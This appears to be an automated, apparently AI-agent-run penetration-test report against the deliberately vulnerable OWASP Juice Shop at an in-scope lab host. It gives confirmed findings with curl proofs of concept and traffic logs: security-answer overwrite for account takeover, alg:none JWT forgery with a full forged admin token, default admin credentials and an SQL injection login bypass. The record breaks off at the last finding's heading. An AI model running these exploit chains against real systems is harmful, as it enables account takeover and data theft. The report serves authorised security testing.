# Task #14 — Report

- **Objective:** identify security vulnerabilities in the application, strictly within http://juice:3000.
- **Description:** http://juice:3000
- **Status:** achieved
- **Planner rounds:** 6
- **Coverage:** 14/15 in-scope assets (93.3%)
- **Findings:** 13 · **Facts:** 3 · **Assets:** 15

## Objectives

- [x] Identify and document security vulnerabilities in the web application hosted at http://juice:3000, delivering a list of confirmed findings with the affected endpoints and evidence for each.

## Findings

### #695 — Broken function-level authorization on POST /api/SecurityAnswers/ lets any customer overwrite another user's security answer and reset their password (account takeover)

- **Severity:** critical
- **State:** confirmed
- **From intent:** Attack authentication at http://juice:3000 by attempting SQL injection in the login email field (/rest/user/login) for admin and known accounts, trying default/weak credentials (admin@juice-sh.op), forging or tampering JWTs (alg:none, weak secret) to hijack admin sessions, and abusing the password-reset/security-question flow to take over accounts, confirming any session obtained.

POST /api/SecurityAnswers/ is only gated by "is authenticated", not by role. Any customer-level JWT can create or overwrite the security answer of ANY user (arbitrary UserId in the body). Combined with POST /rest/user/reset-password, this yields account takeover of any account, including administrators, without knowing any password.

Reproduction (all steps executed, victim is a throwaway account registered for the test):
1) Authenticate as an ordinary customer (token payload role="customer").
2) POST /api/SecurityAnswers/ {"UserId":<victim_id>,"SecurityQuestionId":1,"answer":"hijacked123"} -> 201 Created, response stores the hash for the victim (id 25, UserId 28). Note: with a non-existent UserId the request still reaches the DB (500 SQLITE_CONSTRAINT FOREIGN KEY), proving there is no role check.
3) POST /rest/user/reset-password {"email":"<victim_email>","answer":"hijacked123","new":"AttackerOwns1!","repeat":"AttackerOwns1!"} -> 200 OK with the updated user object.
4) POST /rest/user/login {"email":"<victim_email>","password":"AttackerOwns1!"} -> 200, authenticated as the victim.

Related weaknesses observed in the same flow:
- GET /rest/user/security-question?email=... is unauthenticated and discloses the security question for every known email (user enumeration); e.g. admin@juice-sh.op -> "Mother's maiden name?".
- A user with no seeded security answer cannot be reset ("Wrong answer"), and the answer hash is deterministic across users (same plaintext -> same hash), so the answer store is not per-user salted.
- SQL injection attempts in reset-password (answer/email tautologies) were rejected with "Wrong answer to security question" - the reset endpoint is not SQL injectable.

**PoC:**

```
# attacker = low-priv customer JWT (role "customer")
curl -s -X POST http://juice:3000/api/SecurityAnswers/ -H 'Content-Type: application/json' \
 -H "Authorization: Bearer $CUSTOMER_TOKEN" \
 -d '{"UserId":28,"SecurityQuestionId":1,"answer":"hijacked123"}'
# => 201 {"data":{"id":25,"UserId":28,...,"answer":"d505726c..."}}
curl -s -X POST http://juice:3000/rest/user/reset-password -H 'Content-Type: application/json' \
 -d '{"email":"victim...@example.com","answer":"hijacked123","new":"AttackerOwns1!","repeat":"AttackerOwns1!"}'
# => 200 {"user":{"id":28,"email":"victim...@example.com",...}}
curl -s -X POST http://juice:3000/rest/user/login -H 'Content-Type: application/json' \
 -d '{"email":"victim...@example.com","password":"AttackerOwns1!"}'
# => 200 authentication.umail = victim email
```

**Explicitly bound evidence (declared order):**
- Binding #84: supporting, activity #3962
customer-JWT POST /api/SecurityAnswers/ is not role-blocked (reaches DB: 500 FK error for fake UserId); GET with customer token -> 401

```text
{
  "id": 3962,
  "kind": "tool_use",
  "detail": "--- customer token POST /api/SecurityAnswers/ (UserId 998, test) ---\nstatus=500\n{\"message\":\"internal error\",\"errors\":[\"SQLITE_CONSTRAINT: FOREIGN KEY constraint failed\"]}\n--- customer token GET /api/SecurityAnswers/ ---\nstatus=401\n--- customer token PUT to overwrite user 2 (jim) answer? (dry: send same as unknown, expect 401/403) ---\nPUT_api/SecurityAnswers/2 status=401\n<html>\n  <head>\n    <meta charset='utf-8'> \n    <title>UnauthorizedError: error:1E08010C:DECODER routines::unsupported</title>\n    <style>* {\n  margin: 0;\n  padding: 0;\n  outline: 0;\n}\n\nbody {\n  paddi",
  "worker": "worker",
  "node_id": 670,
  "summary": "$ cd work670 && CUST=$(cat cust.jwt) && echo '--- customer token POST /api/SecurityAnswers/ (UserId 998, test) ---' && curl -s -o csa.json -w 'status=%{http_code}\\n' -X POST http://juice:3000/api/SecurityAnswers/ -H 'Content-Type: application/json' -H \"Authorization: Bearer $CUST\" -d '{\"UserId\":998,\"SecurityQuestionId\":1,\"answer\":\"custtest\"}' && head -c 300 csa.json && echo && echo '--- customer token GET /api/SecurityAnswers/ ---' && curl -s -o /dev/null -w 'status=%{http_code}\\n' http://juice:",
  "created_at": "2026-11-09 02:33:19.895477+00:00"
}
```

- Binding #85: proof, activity #3965
full takeover PoC: customer token overwrites victim's security answer (201) -> reset-password (200) -> login as victim (200)

```text
{
  "id": 3965,
  "kind": "tool_use",
  "detail": "attacker token role: customer\nvictim registered: 201 28 victim1794191613@example.com\noverwrite victim security answer: 201 {\"status\":\"success\",\"data\":{\"id\":25,\"UserId\":28,\"SecurityQuestionId\":1,\"answer\":\"d505726caafa55b89afdce0aad18493e8560710a256fc0a5b101d85a60127572\",\"updatedAt\":\"2026-11-09T02:33:33.738Z\",\"createdAt\":\"2\nreset victim password: 200 {\"user\":{\"id\":28,\"username\":\"\",\"email\":\"victim1794191613@example.com\",\"password\":\"4be9d6ff974de705dab065dc594ac902\",\"role\":\"customer\",\"deluxeToken\":\"\",\"lastLogi\nlogin as victim with attacker-chosen password: 200 victim1794191613@example.com\n",
  "worker": "worker",
  "node_id": 670,
  "summary": "$ cd work670 && python3 takeover_poc.py 2>&1",
  "created_at": "2026-11-09 02:33:33.911752+00:00"
}
```


### #694 — JWT signature bypass via alg:none allows forging an admin token and reading admin-only data

- **Severity:** critical
- **State:** confirmed
- **From intent:** Attack authentication at http://juice:3000 by attempting SQL injection in the login email field (/rest/user/login) for admin and known accounts, trying default/weak credentials (admin@juice-sh.op), forging or tampering JWTs (alg:none, weak secret) to hijack admin sessions, and abusing the password-reset/security-question flow to take over accounts, confirming any session obtained.

The API accepts a JSON Web Token with header {"typ":"JWT","alg":"none"} and an empty signature. Since the payload is attacker-controlled and trusted verbatim, any user can mint an admin token without the signing key.

Steps:
1) Obtain any low-privilege token: POST /rest/user/login {"email":"' OR email='jim@juice-sh.op'--","password":"x"} -> customer JWT (payload data.role="customer", data.id=2).
2) Decode the payload, set data.role="admin", data.id=1, data.email="admin@juice-sh.op", re-encode, set header to {"typ":"JWT","alg":"none"} and leave the signature empty (trailing dot).
3) Send the forged token:
   GET /api/SecurityAnswers/  -> HTTP 200 with every user's security-answer hash (real customer token -> 401).
   GET /api/PrivacyRequests/  -> HTTP 200 (unauthenticated / non-admin -> 401).

A real RS256-signed customer token is rejected by these routes (401), while the unsigned forged token is accepted, proving the signature is not verified.

Note: HS256 variants with common secrets were prepared but not needed; the alg:none bypass succeeded first.

**PoC:**

```
# header {"typ":"JWT","alg":"none"}, admin payload, empty signature:
FORGED='eyJ0eXAiOiJKV1QiLCJhbGciOiJub25lIn0.eyJkYXRhIjp7ImlkIjoxLCJ1c2VybmFtZSI6IiIsImVtYWlsIjoiYWRtaW5AanVpY2Utc2gub3AiLCJwYXNzd29yZCI6ImU1NDFjYTdlY2Y3MmI4ZDEyODY0NzRmYzYxM2U1ZTQ1Iiwicm9sZSI6ImFkbWluIiwuLi59LCJiaWQiOjIsImlhdCI6MTc5NDE5MTQyNn0.'
curl -s -o /dev/null -w '%{http_code}' http://juice:3000/api/SecurityAnswers/ -H "Authorization: Bearer $FORGED"
# => 200 (all users' security answer hashes returned)
curl -s -o /dev/null -w '%{http_code}' http://juice:3000/api/SecurityAnswers/ -H "Authorization: Bearer $REAL_CUSTOMER_TOKEN"
# => 401
```

**Explicitly bound evidence (declared order):**
- Binding #79: proof, traffic #17400
GET /api/SecurityAnswers/ with forged alg:none admin token -> 200, returns all users' hashed security answers

```text
{
  "id": 17400,
  "url": "http://juice:3000/api/SecurityAnswers/",
  "method": "GET",
  "status": 200,
  "node_id": null,
  "request": {
    "url": "http://juice:3000/api/SecurityAnswers/",
    "body": "",
    "method": "GET",
    "headers": {
      "Host": "juice:3000",
      "Accept": "*/*",
      "Connection": "keep-alive",
      "User-Agent": "python-httpx/0.28.1",
      "Authorization": "Bearer eyJ0eXAiOiJKV1QiLCJhbGciOiJub25lIn0.eyJkYXRhIjp7ImlkIjoxLCJ1c2VybmFtZSI6IiIsImVtYWlsIjoiYWRtaW5AanVpY2Utc2gub3AiLCJwYXNzd29yZCI6ImU1NDFjYTdlY2Y3MmI4ZDEyODY0NzRmYzYxM2U1ZTQ1Iiwicm9sZSI6ImFkbWluIiwiZGVsdXhlVG9rZW4iOiIiLCJsYXN0TG9naW5JcCI6IiIsInByb2ZpbGVJbWFnZSI6ImFzc2V0cy9wdWJsaWMvaW1hZ2VzL3VwbG9hZHMvZGVmYXVsdC5zdmciLCJ0b3RwU2VjcmV0IjoiIiwiaXNBY3RpdmUiOnRydWUsImNyZWF0ZWRBdCI6IjIwMjYtMTEtMDkgMDI6Mjg6NTAuNjkzICswMDowMCIsInVwZGF0ZWRBdCI6IjIwMjYtMTEtMDkgMDI6Mjg6NTAuNjkzICswMDowMCIsImRlbGV0ZWRBdCI6bnVsbH0sImJpZCI6MiwiaWF0IjoxNzk0MTkxNDI2fQ.",
      "Accept-Encoding": "gzip, deflate, br, zstd"
    }
  },
  "response": {
    "body": "{\"status\":\"success\",\"data\":[{\"UserId\":1,\"SecurityQuestionId\":2,\"id\":1,\"answer\":\"db8b1e81c9a3e9ed03ae162f3197209977bc68c5b095c6ed4d163baa653f48a0\",\"createdAt\":\"2026-11-09T02:28:50.738Z\",\"updatedAt\":\"2026-11-09T02:28:50.738Z\"},{\"UserId\":2,\"SecurityQuestionId\":1,\"id\":2,\"answer\":\"d2425fd880e7f38c5b091a2aa32c89e7de94f0aee517ba8a6025e1287acefade\",\"createdAt\":\"2026-11-09T02:28:50.762Z\",\"updatedAt\":\"2026-11-09T02:28:50.762Z\"},{\"UserId\":3,\"SecurityQuestionId\":10,\"id\":3,\"answer\":\"afba0d71978fac68c89e6ba6a9f3442c1cf4b3027671902149c7c0781cdd0b6f\",\"createdAt\":\"2026-11-09T02:28:50.784Z\",\"updatedAt\":\"2026-11-09T02:28:50.784Z\"},{\"UserId\":5,\"SecurityQuestionId\":7,\"id\":4,\"answer\":\"204f63f5dece37ea4df3f29050cba038ea5b32d7ae86cd948975b6ca74e313b9\",\"createdAt\":\"2026-11-09T02:28:50.830Z\",\"updatedAt\":\"2026-11-09T02:28:50.830Z\"},{\"UserId\":6,\"SecurityQuestionId\":10,\"id\":5,\"answer\":\"08c8793987e93173b1cb4b1b24001e195fee3610450888afffd710c887c0cc48\",\"createdAt\":\"2026-11-09T02:28:50.875Z\",\"updatedAt\":\"2026-11-09T02:28:50.875Z\"},{\"UserId\":7,\"SecurityQuestionId\":7,\"id\":6,\"answer\":\"c4f2d6c5215446a069f5487086c6f65a53b9e719a9ab699aea85c9e1ce56927b\",\"createdAt\":\"2026-11-09T02:28:50.898Z\",\"updatedAt\":\"2026-11-09T02:28:50.898Z\"},{\"UserId\":8,\"SecurityQuestionId\":8,\"id\":7,\"answer\":\"f714720833fad2b9b54d04b6b8c7f621669f895a95c2380f1da096f33919cc1b\",\"createdAt\":\"2026-11-09T02:28:50.919Z\",\"updatedAt\":\"2026-11-09T02:28:50.919Z\"},{\"UserId\":9,\"SecurityQuestionId\":1,\"id\":8,\"answer\":\"fd716fef5eeb6ea6aec1152f3546e13af619a21efcb2dde60095c9a33139bb23\",\"createdAt\":\"2026-11-09T02:28:50.940Z\",\"updatedAt\":\"2026-11-09T02:28:50.940Z\"},{\"UserId\":10,\"SecurityQuestionId\":1,\"id\":9,\"answer\":\"d19ed0704fb17e91783d817573a31b31fa854ba43cd24e83cf3fe239e62b291c\",\"createdAt\":\"2026-11-09T02:28:50.959Z\",\"updatedAt\":\"2026-11-09T02:28:50.959Z\"},{\"UserId\":11,\"SecurityQuestionId\":8,\"id\":10,\"answer\":\"7d8268635173723dee3efcac0b777e966faa192f887872c11677e26f8fe17d6e\",\"createdAt\":\"2026-11-09T02:28:50.982Z\",\"updatedAt\":\"2026-11-09T02:28:50.982Z\"},{\"UserId\":12,\"SecurityQuestionId\":9,\"id\":11,\"answer\":\"a4a92267c1e498456525d10a4daa2a8d162fba4cd57424ed829518cfde06d144\",\"createdAt\":\"2026-11-09T02:28:51.008Z\",\"updatedAt\":\"2026-11-09T02:28:51.008Z\"},{\"UserId\":13,\"SecurityQuestionId\":7,\"id\":12,\"answer\":\"20a257391db163bf0149fe64d04236548fc30cddae8304417d9dae791e78c910\",\"createdAt\":\"2026-11-09T02:28:51.037Z\",\"updatedAt\":\"2026-11-09T02:28:51.037Z\"},{\"UserId\":14,\"SecurityQuestionId\":1,\"id\":13,\"answer\":\"4174bbb06244ddf551712a39de34463eb35b7b557a282bec3df9441525b2b636\",\"createdAt\":\"2026-11-09T02:28:51.088Z\",\"updatedAt\":\"2026-11-09T02:28:51.088Z\"},{\"UserId\":15,\"SecurityQuestionId\":7,\"id\":14,\"answer\":\"1a894c9b830f4faaa8f16fa331d59a114e66c74687ff1817e1bfb3e3bd723957\",\"createdAt\":\"2026-11-09T02:28:51.110Z\",\"updatedAt\":\"2026-11-09T02:28:51.110Z\"},{\"UserId\":16,\"SecurityQuestionId\":12,\"id\":15,\"answer\":\"7ec07c10ded9d8dbc15b61c9ddb7f6fde7ae5966465bb367d326dd8680df8d97\",\"createdAt\":\"2026-11-09T02:28:51.140Z\",\"updatedAt\":\"2026-11-09T02:28:51.140Z\"},{\"UserId\":17,\"SecurityQuestionId\":10,\"id\":16,\"answer\":\"36481637c39bdc7ac3b2464ca726cd492c8a700f0410cc7c474e79a9f987d10a\",\"createdAt\":\"2026-11-09T02:28:51.167Z\",\"updatedAt\":\"2026-11-09T02:28:51.167Z\"},{\"UserId\":20,\"SecurityQuestionId\":10,\"id\":17,\"answer\":\"ec41931c3f53c21d4540429918097df275fc996654d303125cc026dc633a8234\",\"createdAt\":\"2026-11-09T02:28:51.313Z\",\"updatedAt\":\"2026-11-09T02:28:51.313Z\"},{\"UserId\":21,\"SecurityQuestionId\":10,\"id\":18,\"answer\":\"b4c1f242c023965e9bfcf3d8fd369b03d7efd113c5ef013c001d209f6d2ee8c2\",\"createdAt\":\"2026-11-09T02:28:51.372Z\",\"updatedAt\":\"2026-11-09T02:28:51.372Z\"},{\"UserId\":23,\"SecurityQuestionId\":10,\"id\":19,\"answer\":\"81a51aeb6fc34d7d93b416bcf2bc099905acc8019519a0998cd1a41fdadd61bc\",\"createdAt\":\"2026-11-09T02:28:51.429Z\",\"updatedAt\":\"2026-11-09T02:28:51.429Z\"},{\"UserId\":24,\"SecurityQuestionId\":14,\"id\":20,\"answer\":\"20626f4a03407bcf577fb75bde68cffaf94bce603c6e84a67926de58b4e73e03\",\"createdAt\":\"2026-11-09T02:28:51.457Z\",\"updatedAt\":\"2026-11-09T02:28:51.457Z\"},{\"UserId\":18,\"SecurityQuestionId\":14,\"id\":21,\"answer\":\"20f745f2273f83e00d815ddbf0795eede275d0d57cc29b8bd153057a6ecd8777\",\"createdAt\":\"2026-11-09T02:28:56.984Z\",\"updatedAt\":\"2026-11-09T02:28:56.984Z\"},{\"UserId\":19,\"SecurityQuestionId\":10,\"id\":22,\"answer\":\"c17784023efa4ab2789eff0bb2dd3a66f0d9b0514a1fdbf400946480c9f9b67f\",\"createdAt\":\"2026-11-09T02:28:56.984Z\",\"updatedAt\":\"2026-11-09T02:28:56.984Z\"}]}",
    "status": 200,
    "headers": {
      "Date": "Mon, 09 Nov 2026 02:30:59 GMT",
      "ETag": "W/\"1130-8QD1bVD/OkB9Ndpm2W6P5n6VAnc\"",
      "Vary": "Acce
[excerpt truncated; full stored snapshot is in JSON export]
```

- Binding #80: baseline, traffic #17399
GET /api/SecurityAnswers/ with non-admin/invalid token -> 401 UnauthorizedError

```text
{
  "id": 17399,
  "url": "http://juice:3000/api/SecurityAnswers/",
  "method": "GET",
  "status": 401,
  "node_id": null,
  "request": {
    "url": "http://juice:3000/api/SecurityAnswers/",
    "body": "",
    "method": "GET",
    "headers": {
      "Host": "juice:3000",
      "Accept": "*/*",
      "Connection": "keep-alive",
      "User-Agent": "python-httpx/0.28.1",
      "Authorization": "Bearer CUSTOMER_TOKEN_PLACEHOLDER",
      "Accept-Encoding": "gzip, deflate, br, zstd"
    }
  },
  "response": {
    "body": "<html>\n  <head>\n    <meta charset='utf-8'> \n    <title>UnauthorizedError: Invalid token: no header in signature &#39;CUSTOMER_TOKEN_PLACEHOLDER&#39;</title>\n    <style>* {\n  margin: 0;\n  padding: 0;\n  outline: 0;\n}\n\nbody {\n  padding: 80px 100px;\n  font: 13px \"Helvetica Neue\", \"Lucida Grande\", \"Arial\";\n  background: #ECE9E9 -webkit-gradient(linear, 0% 0%, 0% 100%, from(#fff), to(#ECE9E9));\n  background: #ECE9E9 -moz-linear-gradient(top, #fff, #ECE9E9);\n  background-repeat: no-repeat;\n  color: #555;\n  -webkit-font-smoothing: antialiased;\n}\nh1, h2 {\n  font-size: 22px;\n  color: #343434;\n}\nh1 em, h2 em {\n  padding: 0 5px;\n  font-weight: normal;\n}\nh1 {\n  font-size: 60px;\n}\nh2 {\n  margin-top: 10px;\n}\nul li {\n  list-style: none;\n}\n#stacktrace {\n  margin-left: 60px;\n}\n</style>\n  </head>\n  <body>\n    <div id=\"wrapper\">\n      <h1>OWASP Juice Shop (Express ^4.22.1)</h1>\n      <h2><em>401</em> UnauthorizedError: Invalid token: no header in signature &#39;CUSTOMER_TOKEN_PLACEHOLDER&#39;</h2>\n      <ul id=\"stacktrace\"></ul>\n    </div>\n  </body>\n</html>\n",
    "status": 401,
    "headers": {
      "Date": "Mon, 09 Nov 2026 02:30:59 GMT",
      "Vary": "Accept-Encoding",
      "Connection": "keep-alive",
      "Keep-Alive": "timeout=5",
      "Content-Type": "text/html; charset=utf-8",
      "X-Recruiting": "/#/jobs",
      "Feature-Policy": "payment 'self'",
      "X-Frame-Options": "SAMEORIGIN",
      "Content-Encoding": "br",
      "Transfer-Encoding": "chunked",
      "X-Content-Type-Options": "nosniff",
      "Access-Control-Allow-Origin": "*"
    }
  },
  "created_at": "2026-11-09 02:30:59.150897+00:00"
}
```

- Binding #81: supporting, traffic #17390
GET /api/PrivacyRequests/ with forged alg:none token -> 200 (admin-only route)

```text
{
  "id": 17390,
  "url": "http://juice:3000/api/PrivacyRequests/",
  "method": "GET",
  "status": 200,
  "node_id": null,
  "request": {
    "url": "http://juice:3000/api/PrivacyRequests/",
    "body": "",
    "method": "GET",
    "headers": {
      "Host": "juice:3000",
      "Accept": "*/*",
      "Connection": "keep-alive",
      "User-Agent": "python-httpx/0.28.1",
      "Authorization": "Bearer eyJ0eXAiOiJKV1QiLCJhbGciOiJub25lIn0.eyJkYXRhIjp7ImlkIjoxLCJ1c2VybmFtZSI6IiIsImVtYWlsIjoiYWRtaW5AanVpY2Utc2gub3AiLCJwYXNzd29yZCI6ImU1NDFjYTdlY2Y3MmI4ZDEyODY0NzRmYzYxM2U1ZTQ1Iiwicm9sZSI6ImFkbWluIiwiZGVsdXhlVG9rZW4iOiIiLCJsYXN0TG9naW5JcCI6IiIsInByb2ZpbGVJbWFnZSI6ImFzc2V0cy9wdWJsaWMvaW1hZ2VzL3VwbG9hZHMvZGVmYXVsdC5zdmciLCJ0b3RwU2VjcmV0IjoiIiwiaXNBY3RpdmUiOnRydWUsImNyZWF0ZWRBdCI6IjIwMjYtMTEtMDkgMDI6Mjg6NTAuNjkzICswMDowMCIsInVwZGF0ZWRBdCI6IjIwMjYtMTEtMDkgMDI6Mjg6NTAuNjkzICswMDowMCIsImRlbGV0ZWRBdCI6bnVsbH0sImJpZCI6MiwiaWF0IjoxNzk0MTkxNDI2fQ.",
      "Accept-Encoding": "gzip, deflate, br, zstd"
    }
  },
  "response": {
    "body": "{\"status\":\"success\",\"data\":[]}",
    "status": 200,
    "headers": {
      "Date": "Mon, 09 Nov 2026 02:30:55 GMT",
      "ETag": "W/\"1e-JkPcI+pGj7BBTxOuZTVVIm91zaY\"",
      "Vary": "Accept-Encoding",
      "Connection": "keep-alive",
      "Keep-Alive": "timeout=5",
      "Content-Type": "application/json; charset=utf-8",
      "X-Recruiting": "/#/jobs",
      "Content-Length": "30",
      "Feature-Policy": "payment 'self'",
      "X-Frame-Options": "SAMEORIGIN",
      "X-Content-Type-Options": "nosniff",
      "Access-Control-Allow-Origin": "*"
    }
  },
  "created_at": "2026-11-09 02:30:55.330193+00:00"
}
```

- Binding #82: proof, activity #3894
jwt_tamper.py: customer token payload re-signed with alg=none accepted by /api/Users/ (HTTP 200)

```text
{
  "id": 3894,
  "kind": "tool_use",
  "detail": "customer login: 200\ncustomer payload: {\"data\": {\"id\": 2, \"username\": \"\", \"email\": \"jim@juice-sh.op\", \"password\": \"e541ca7ecf72b8d1286474fc613e5e45\", \"role\": \"customer\", \"deluxeToken\": \"\", \"lastLoginIp\": \"\", \"profileImage\": \"assets/public/images/uploads/default.svg\", \"totpSecret\": \"\", \"isActive\": true, \"createdAt\": \"2026-11-09 02:28:50.693 +00:00\", \"updatedAt\": \"2026-11-09 02:28:50.693 +00:00\", \"deletedAt\": null}, \"bid\": 2, \"iat\": 1794191426}\nbaseline /api/Users with customer token: 200\nalg=none, empty sig          -> HTTP 200 ACCEPTED\n   FORGED ADMIN TOKEN ACCEPTED: eyJ0eXAiOiJKV1QiLCJhbGciOiJub25lIn0.eyJkYXRhIjp7ImlkIjoxLCJ1c2VybmFtZSI6IiIsImVt ...\n",
  "worker": "worker",
  "node_id": 670,
  "summary": "$ cd work670 && python3 jwt_tamper.py 2>&1 | tail -40",
  "created_at": "2026-11-09 02:30:26.006327+00:00"
}
```

- Binding #83: verification, activity #3903
matrix: /api/SecurityAnswers/ and /api/PrivacyRequests/ return 200 for forged alg:none token but 401 for real customer token

```text
{
  "id": 3903,
  "kind": "tool_use",
  "detail": "/rest/user/authentication-details/ [NONE] -> 401\n/rest/user/authentication-details/ [CUST] -> 200\n/rest/user/authentication-details/ [FORGED] -> 200\n\n/api/SecurityAnswers/ [NONE] -> 401\n/api/SecurityAnswers/ [CUST] -> 401\n/api/SecurityAnswers/ [FORGED] -> 200\n\n/rest/admin/application-version [NONE] -> 200\n/rest/admin/application-version [CUST] -> 200\n/rest/admin/application-version [FORGED] -> 200\n\n/api/PrivacyRequests/ [NONE] -> 401\n/api/PrivacyRequests/ [CUST] -> 401\n/api/PrivacyRequests/ [FORGED] -> 200\n\n/api/Recycles/ [NONE] -> 200\n/api/Recycles/ [CUST] -> 200\n/api/Recycles/ [FORGED] -> 200\n\n",
  "worker": "worker",
  "node_id": 670,
  "summary": "$ cd work670 && FORGED=$(cat forged_admin.jwt) && CUST=$(cat cust.jwt) && for ep in \"/rest/user/authentication-details/\" \"/api/SecurityAnswers/\" \"/rest/admin/application-version\" \"/api/PrivacyRequests/\" \"/api/Recycles/\"; do for who in NONE CUST FORGED; do if [ \"$who\" = \"NONE\" ]; then echo -n \"$ep [$who] -> \"; curl -s -o /dev/null -w '%{http_code}\\n' \"http://juice:3000$ep\"; else eval T=\\$$who; echo -n \"$ep [$who] -> \"; curl -s -o /dev/null -w '%{http_code}\\n' \"http://juice:3000$ep\" -H \"Authorizat",
  "created_at": "2026-11-09 02:30:46.354106+00:00"
}
```


### #693 — Default administrator credentials (admin@juice-sh.op / admin123) grant full admin access and the JWT leaks the MD5 password hash

- **Severity:** high
- **State:** confirmed
- **From intent:** Attack authentication at http://juice:3000 by attempting SQL injection in the login email field (/rest/user/login) for admin and known accounts, trying default/weak credentials (admin@juice-sh.op), forging or tampering JWTs (alg:none, weak secret) to hijack admin sessions, and abusing the password-reset/security-question flow to take over accounts, confirming any session obtained.

The seeded administrator account still uses the stock password `admin123`. A plain login with the documented default returns a full admin JWT.

POST /rest/user/login {"email":"admin@juice-sh.op","password":"admin123"} -> HTTP 200
{"authentication":{"token":"eyJ0eXAiOiJKV1QiLCJhbGciOiJSUzI1NiJ9...","bid":1,"umail":"admin@juice-sh.op"}}
Base64 payload: {"data":{"id":1,"email":"admin@juice-sh.op","password":"0192023a7bbd73250516f069df18b500","role":"admin",...}}
- role is admin; `password` is the unsalted MD5 of "admin123" (0192023a7bbd73250516f069df18b500) exposed inside the token.
- The token grants GET /api/Users/ -> 200 with all 24 accounts (401 without token), i.e. full administrative directory access.

Same response confirms password hashes are unsalted MD5, so a database/token leak allows instant cracking.

**PoC:**

```
curl -s -X POST http://juice:3000/rest/user/login -H 'Content-Type: application/json' \
  -d '{"email":"admin@juice-sh.op","password":"admin123"}'
# => 200 token payload: {"data":{"id":1,"email":"admin@juice-sh.op","password":"0192023a7bbd73250516f069df18b500","role":"admin"}}
# md5("admin123") = 0192023a7bbd73250516f069df18b500
TOKEN=$(...); curl -s http://juice:3000/api/Users/ -H "Authorization: Bearer $TOKEN" -w '%{http_code}'
# => 200 (24 users); without token => 401
```

**Explicitly bound evidence (declared order):**
- Binding #77: proof, activity #3876
curl POST /rest/user/login admin@juice-sh.op/admin123 -> 200 with role admin token

```text
{
  "id": 3876,
  "kind": "tool_use",
  "detail": "200\nHTTP/1.1 200 OK\r\nAccess-Control-Allow-Origin: *\r\nX-Content-Type-Options: nosniff\r\nX-Frame-Options: SAMEORIGIN\r\nFeature-Policy: payment 'self'\r\nX-Recruiting: /#/jobs\r\nContent-Type: application/json; charset=utf-8\r\nContent-Length: 784\r\nETag: W/\"310-uS2PImc1qO1W8+9ZJuZ5Ls6Ou98\"\r\nVary: Accept-Encoding\r\nDate: Mon, 09 Nov 2026 02:29:58 GMT\r\nConnection: keep-alive\r\nKeep-Alive: timeout=5\r\n\r\n{\"authentication\":{\"token\":\"eyJ0eXAiOiJKV1QiLCJhbGciOiJSUzI1NiJ9.eyJkYXRhIjp7ImlkIjoxLCJ1c2VybmFtZSI6IiIsImVtYWlsIjoiYWRtaW5AanVpY2Utc2gub3AiLCJwYXNzd29yZCI6IjAxOTIwMjNhN2JiZDczMjUwNTE2ZjA2OWRmMThiNTAwIiwicm9sZSI6ImFkbWluIiwiZGVsdXhlVG9rZW4iOiIiLCJsYXN0TG9naW5JcCI6IiIsInByb2ZpbGVJbWFnZSI6ImFzc2V0cy9wdWJsaWMvaW1hZ2VzL3VwbG9hZHMvZGVmYXVsdEFkbWluLnBuZyIsInRvdHBTZWNyZXQiOiIiLCJpc0FjdGl2ZSI6dHJ1ZSwiY3JlYXRlZEF0IjoiMjAyNi0xMS0wOSAwMjoyODo1MC42OTIgKzAwOjAwIiwidXBkYXRlZEF0IjoiMjAyNi0xMS0wOSAwMjoyODo1MC42OTIgKzAwOjAwIiwiZGVsZXRlZEF0IjpudWxsfSwiYmlkIjoxLCJpYXQiOjE3OTQxOTEzOTh9.LEH4O9eid4AqmQDELL-BuZfVdJTHsYR8v3u8Nml2k_hfHH_ED7M54-wH4UvAtYRdCpSU2fGqHmwS6j2yvBcIc3gcJaeUrTHQaMeH-3s-fbpVlUwEJ4QLl8Qqei6EHHogOrD2_Yz3uNNfSPqQB38jbhNZR07EueIh__T4meChXXc\",\"bid\":1,\"umail\":\"admin@juice-sh.op\"}}",
  "worker": "worker",
  "node_id": 670,
  "summary": "$ mkdir -p work670 && cd work670 && curl -s -i -X POST http://juice:3000/rest/user/login -H 'Content-Type: application/json' -d '{\"email\":\"admin@juice-sh.op\",\"password\":\"admin123\"}' -o login_admin123.txt -w '%{http_code}\\n'; head -c 1200 login_admin123.txt",
  "created_at": "2026-11-09 02:29:58.185380+00:00"
}
```

- Binding #78: verification, activity #3882
same token used to list /api/Users/ (200, 24 users) while unauthenticated request returns 401

```text
{
  "id": 3882,
  "kind": "tool_use",
  "detail": "admin_status=200\nusers: 24\n1 admin@juice-sh.op admin None\n2 jim@juice-sh.op customer None\n3 bender@juice-sh.op customer None\n4 bjoern.kimminich@gmail.com admin None\n5 ciso@juice-sh.op deluxe None\n6 support@juice-sh.op admin None\n7 morty@juice-sh.op customer None\n8 mc.safesearch@juice-sh.op customer None\n9 J12934@juice-sh.op admin None\n10 wurstbrot@juice-sh.op admin None\n11 amy@juice-sh.op customer None\n12 bjoern@juice-sh.op admin None\n13 bjoern@owasp.org deluxe None\n15 accountant@juice-sh.op accounting None\n16 uvogin@juice-sh.op customer None\n17 demo customer None\n18 john@juice-sh.op customer None\n19 emma@juice-sh.op customer None\n20 stan@juice-sh.op deluxe None\n21 ethereum@juice-sh.op deluxe None\n22 testing@juice-sh.op admin None\n23 cloud-admin@juice-sh.op admin None\n24 basil@juice-sh.op customer None\n25 idor1@test.local customer None\n--- no-token baseline ---\nnoauth_status=401\n<html>\n  <head>\n    <meta charset='utf-8'> \n    <title>UnauthorizedError: No Authorization header was found</title>\n    <style>* {\n  margin: 0;\n  padding: 0;\n  outline: 0;\n}\n\nbody {\n  padding: 80px 10",
  "worker": "worker",
  "node_id": 670,
  "summary": "$ cd work670 && TOK=$(cat admin.jwt) && curl -s \"http://juice:3000/api/Users/\" -H \"Authorization: Bearer $TOK\" -o users.json -w 'admin_status=%{http_code}\\n' && python3 -c \"\nimport json\nd=json.load(open('users.json'))\nprint('users:',len(d.get('data',[])))\nfor u in d['data']: print(u['id'],u['email'],u.get('role'),u.get('password'))\n\" && echo '--- no-token baseline ---' && curl -s -o noauth_users.json -w 'noauth_status=%{http_code}\\n' \"http://juice:3000/api/Users/\" && head -c 200 noauth_users.jso",
  "created_at": "2026-11-09 02:30:06.108245+00:00"
}
```


### #691 — SQL injection in /rest/user/login email field bypasses authentication and yields an admin session

- **Severity:** critical
- **State:** confirmed
- **From intent:** Attack authentication at http://juice:3000 by attempting SQL injection in the login email field (/rest/user/login) for admin and known accounts, trying default/weak credentials (admin@juice-sh.op), forging or tampering JWTs (alg:none, weak secret) to hijack admin sessions, and abusing the password-reset/security-question flow to take over accounts, confirming any session obtained.

